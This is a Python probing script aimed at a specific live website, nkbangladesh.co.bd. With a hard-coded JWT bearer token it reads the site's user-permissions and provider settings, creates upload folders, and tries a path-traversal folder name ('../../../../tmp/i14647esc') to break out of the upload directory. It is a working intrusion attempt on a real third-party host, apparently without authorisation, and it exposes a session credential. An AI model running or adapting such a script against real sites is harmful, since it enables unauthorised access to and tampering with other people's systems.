import json, urllib.request, urllib.error
BASE='https://nkbangladesh.co.bd'
JWT='eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6MiwiaWF0IjoxNzk2MTgyMzQ1LCJleHAiOjE3OTg3NzQzNDV9.4odKyiHZhRTEeYRRG3EtF3CYDq2O0HBPPlT0VGM0QS8'
UA='Mozilla/5.0'
def req(path, method='GET', body=None, timeout=25, auth=True):
    h={'User-Agent':UA}
    if auth: h['Authorization']='Bearer '+JWT
    data=None
    if body is not None:
        data=json.dumps(body).encode(); h['Content-Type']='application/json'
    r=urllib.request.Request(BASE+path,data=data,method=method,headers=h)
    try:
        resp=urllib.request.urlopen(r,timeout=timeout)
        return resp.status, resp.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8','replace')
    except Exception as e:
        return -1, repr(e)

# read-only: advanced settings
st,b=req('/users-permissions/advanced'); print('ADV_GET',st,b[:300].replace('\n',' '))
# read-only: providers config (grant)
st,b=req('/users-permissions/providers'); print('PROVIDERS_GET',st,b[:300].replace('\n',' '))
# read-only: upload folders
st,b=req('/upload/folders?page=1&pageSize=10'); print('FOLDERS_GET',st,b[:400].replace('\n',' '))
# create benign folder
st,b=req('/upload/folders','POST',{'name':'i14647fold','parent':None}); print('FOLDER_CREATE',st,b[:300].replace('\n',' '))
# traversal folder name
st,b=req('/upload/folders','POST',{'name':'../../../../tmp/i14647esc','parent':None}); print('FOLDER_TRAV',st,b[:300].replace('\n',' '))
# list again
st,b=req('/upload/folders?page=1&pageSize=50'); print('FOLDERS_LIST2',st,b[:700].replace('\n',' '))
print('FB_DONE')
